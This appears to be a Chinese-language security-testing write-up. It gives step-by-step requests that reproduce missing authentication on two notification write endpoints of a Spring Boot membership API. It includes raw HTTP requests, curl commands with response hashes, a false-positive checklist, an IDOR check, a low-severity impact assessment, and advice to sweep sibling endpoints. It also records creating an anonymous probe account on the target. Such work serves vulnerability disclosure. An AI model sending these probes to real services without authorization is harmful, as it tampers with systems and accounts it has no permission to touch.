# /client-api 通知中心写端点缺失鉴权过滤器 —— 复现手册

## 一、适用面与前置条件
- 目标形态：自研会员 / 代充 / LLM 中转站会员端 API，路径前缀 `/client-api/*`，
  Spring Boot 部署在高位端口（本例 :8400），响应统一 JSON 信封 `{"code","msg","data"}`。
- 凭据要求：**零**。不需要账号、Cookie、Authorization、device-id。
- 通道要求：`curl --noproxy '*'` 直连。走本机或平台 mitm 代理会改写响应体/超时，
  是本类目标最常见的假阴性来源。
- 节奏：串行 ≥3s，只做点值验证，不做批量。

## 二、六发复现（每条都记录 状态码 / 字节数 / md5 三件套）

### 0) 基线 —— 同族读端点鉴权在位
```
GET /client-api/getUnreadNoticeCount HTTP/1.1
Host: <HOST>:8400
```
```
HTTP/1.1 200 (len=62)
{"code":401,"msg":"Token为空，请重新登录","data":null}   md5=850b8a8be05325acae579f87898d2969
```
这一发的作用不是找漏洞，而是证明「通道正常 + 该控制器确实配了鉴权」，
从而排除「整个通知控制器无鉴权」这一替代解释。

### 1) 匿名打写端点 #1 —— markAllNoticeAsRead
```
POST /client-api/markAllNoticeAsRead HTTP/1.1
Host: <HOST>:8400
Content-Type: application/json
Content-Length: 2

{}
```
```
HTTP/1.1 200 (len=45)
{"code":200,"msg":"请求成功","data":null}   md5=c33ce52b9dec37dccdf369c463f6e7e1
```

### 2) 匿名打写端点 #2 —— markNoticeAsRead（noticeId 走 query）
```
POST /client-api/markNoticeAsRead?noticeId=1 HTTP/1.1
Host: <HOST>:8400
Content-Type: application/json
Content-Length: 2

{}
```
```
HTTP/1.1 200 (len=45)
{"code":200,"msg":"请求成功","data":null}   md5=c33ce52b9dec37dccdf369c463f6e7e1
```
与上一条 **逐字节相同**。

### 3) 伪 Bearer 对照 —— 证明服务端根本不解析 Authorization
```
POST /client-api/markAllNoticeAsRead HTTP/1.1
Host: <HOST>:8400
Content-Type: application/json
Authorization: Bearer zzFAKEtoken118340

{}
```
```
HTTP/1.1 200 (len=45)   md5=c33ce52b9dec37dccdf369c463f6e7e1
```
与不带 token 完全相同 ⇒ 这是**鉴权过滤器整体缺席**，而不是「token 校验失败」。
同理 `markNoticeAsRead?noticeId=1` 带同一伪 Bearer 也是 200/45B 同 md5。

### 4) 真实会话对照 —— 证明 handler 真实存在、身份分支存在
```
POST /client-api/markAllNoticeAsRead HTTP/1.1
Host: <HOST>:8400
Content-Type: application/json
Authorization: Bearer <自有账号 A 的登录 JWT>

{}
```
```
HTTP/1.1 200 (len=45)
{"code":500,"msg":"标记失败","data":null}   md5=a6d280ef1a6eeea259543c8ad7d333de
```
```
POST /client-api/markNoticeAsRead?noticeId=1   （同一真实 JWT）
→ HTTP/1.1 200 (len=45)
  {"code":200,"msg":"标记成功","data":null}   md5=dcf1572e…
```
匿名请求走的是**无身份旁路**，真实会话才落进「标记成功 / 标记失败」的真实分支。

### 5) 参数绑定自证 —— 确证进入 handler 而非方法/路径兜底
```
POST /client-api/markNoticeAsRead?noticeId=abc HTTP/1.1
Host: <HOST>:8400
Content-Type: application/json

{}
```
```
HTTP/1.1 200 (len=63)
{"code":500,"msg":"系统繁忙，请稍后重试","data":null}   md5=4fdeb39d9e8bbeaa526e12acd1ad4f94
```
`noticeId=abc` → Integer 绑定失败；`noticeId=1` 与 `noticeId=999999999` 均回 45B 业务分支。
说明请求确实进入了 handler 的参数绑定与业务逻辑。

## 三、判据四联（缺一不可）
| # | 判据 | 排除的替代解释 |
|---|------|----------------|
| a | 匿名写端点回 200 + 业务成功信封 | 「需要登录 / 需要 token」 |
| b | 伪造 Bearer 与匿名响应 **md5 完全相同** | 「token 无效所以被拒」（若真在验 token，文案会变） |
| c | 真实 JWT 落入不同分支（标记成功/失败） | 「端点是假的 / 路由兜底 / 方法不存在」 |
| d | 同族读端点仍 401「Token为空」 | 「整个控制器都无鉴权」 |

## 四、常见误判（重要，别把兜底当穿透）
1. **63B「系统繁忙，请稍后重试」md5=4fdeb39d9e8bbeaa526e12acd1ad4f94 不是鉴权被穿过的证据。**
   实测样本：`PUT /client-api/getme`、`DELETE /client-api/getme`、
   `GET /client-api/markAllNoticeAsRead`、`POST /client-api/site/config`
   （全部为方法不匹配）一律返回同一 63B 同 md5 ⇒ 这是 **Spring 全局异常兜底信封**。
   此前据「POST /images/record/delete 匿名 63B = 已穿鉴权」的推断不成立：
   13 条打 GET-only 端点的 POST 样本全部落在该兜底或 404，无一条真实业务回执。
   **做法：任何非 401 的响应都必须先和「随机不存在路径 + 错误方法」的兜底 md5 对齐，
   只有出现新文案 / 新 md5 且语义是业务字段分叉，才算进入新分支。**

2. **不要用 `userId` 参数判 IDOR。** 实测：匿名携带 `?userId=<他人uid>` 或
   body `{"userId":<他人uid>}` 仍回同一 45B 成功信封；真实账号 A 的 token 携带
   `?userId=<B 的 uid>` 仍「标记失败」⇒ 身份只取会话，userId 参数被忽略，
   不构成越权读/写他人数据，只是一个「匿名可调用的写入口」。

3. **不要拿「200」当结论。** 该站所有响应都是 HTTP 200，状态码无判别力，
   必须用 body 的 code/msg + 字节数 + md5 三者做分档。

## 五、副作用与危害评估
- 本轮服务端通知数据集为空：A(uid=1000000732)、B(uid=1000000722) 与本轮匿名注册的
  745(uid=1000000745) 三账号 `getNoticeList` 均 `records=[]/total=0`，
  `getUnreadNoticeCount` 均 `data=0`，匿名调用前后零差分 ⇒ **未观测到实际状态变更，定 low**。
- 若目标有真实通知数据，安全的副作用判据是：只用**自有账号**，比较调用前后
  `GET /client-api/getUnreadNoticeCount` 的 `data` 值（0 → 0 说明无通知，
  非 0 → 0 才说明写入生效）。不要在他人账号上做差分。

## 六、原始证据（逐字节保留）
【缺口头】两个写端点匿名直达业务成功分支：
$ curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' --data '{}' http://<HOST>:8400/client-api/markAllNoticeAsRead
→ 200 len=45 {"code":200,"msg":"请求成功","data":null} md5=c33ce52b9dec37dccdf369c463f6e7e1
$ curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' --data '{}' "http://<HOST>:8400/client-api/markNoticeAsRead?noticeId=1"
→ 200 len=45 同 md5=c33ce52b（与上条逐字节相同）

【完全不校验 Authorization】
$ curl ... -H "Authorization: Bearer zzFAKEtoken118340" -X POST -d '{}' .../markAllNoticeAsRead → 200/45B md5=c33ce52b（与匿名同体）
$ curl ... -H "Authorization: Bearer zzFAKEtoken118340" -X POST -d '{}' ".../markNoticeAsRead?noticeId=1" → 200/45B md5=c33ce52b

【真实会话才进真实分支（证明身份分支存在，匿名走的是无身份旁路）】
$ curl ... -H "Authorization: Bearer <A uid=1000000732 的真实 JWT>" -X POST -d '{}' .../markAllNoticeAsRead → 200/45B {"code":500,"msg":"标记失败"} md5=a6d280ef
$ curl ... -H "Authorization: Bearer <A 同 JWT>" -X POST -d '{}' ".../markNoticeAsRead?noticeId=1" → 200/45B {"code":200,"msg":"标记成功"} md5=dcf1572e

【同族读端点鉴权在位（排除整个控制器无鉴权）】
$ curl -s --noproxy '*' http://<HOST>:8400/client-api/getUnreadNoticeCount → 200/62B {"code":401,"msg":"Token为空，请重新登录"} md5=850b8a8b
$ curl ... -H "Authorization: Bearer <A JWT>" .../getUnreadNoticeCount → 200/42B {"code":200,"msg":"请求成功","data":0}

【参数绑定正常，确证进入 handler 而非方法兜底】
noticeId=abc → 200/63B {"code":500,"msg":"系统繁忙"} md5=4fdeb39d（Integer 绑定失败）；
noticeId=1 与 noticeId=999999999 → 均 200/45B md5=c33ce52b（业务分支）。

【机制纠偏（重要）】
63B「系统繁忙」不是「穿过鉴权」的证据：PUT /client-api/getme、DELETE /client-api/getme、
GET /client-api/markAllNoticeAsRead、POST /client-api/site/config（均为方法不匹配）
全部 200/63B md5=4fdeb39d9e8bbeaa526e12acd1ad4f94
⇒ 该 63B 是 Spring 全局异常兜底信封。此前据 fact 116514「POST /images/record/delete 匿名 63B = 已穿鉴权」
的推断不成立，本轮 13 条 POST 打 GET-only 端点的样本全部落在此兜底或 404，无一条真实业务回执。

【诚实边界（定 low 的理由）】
未证明实际状态变更：A(732)、B(722) 与本轮匿名注册的 745
（POST /wechat/register?wxOpenId=zzanon118340probe 新建，uid=1000000745）
三账号 getNoticeList 均 records=[]/total=0、getUnreadNoticeCount 均 data=0，
服务端通知数据集为空，匿名调用前后零差分；
且匿名携带 ?userId=1000000732 / body {userId:1000000732} 仍同体成功，
A 的 token 携带 ?userId=1000000722(B) 仍「标记失败」
⇒ 身份只取会话、userId 参数被忽略，不构成 IDOR。
已证实的硬事实：这两条写端点的鉴权过滤器整体缺席，匿名请求被当作合法调用并返回业务成功信封。

## 七、复用提示
同前缀（/client-api/*）的目标通常是一族端点共用一套过滤器注册表，
命中本条后应立刻在**同一实例**上按「写动词 + 同前缀」横向筛查其余写端点，
但每条都必须重复上面的判据四联（a+b 定「过滤器缺席」，c 定「handler 真实」，
d 定「不是整个控制器没鉴权」），不要用一条命中推断一整片。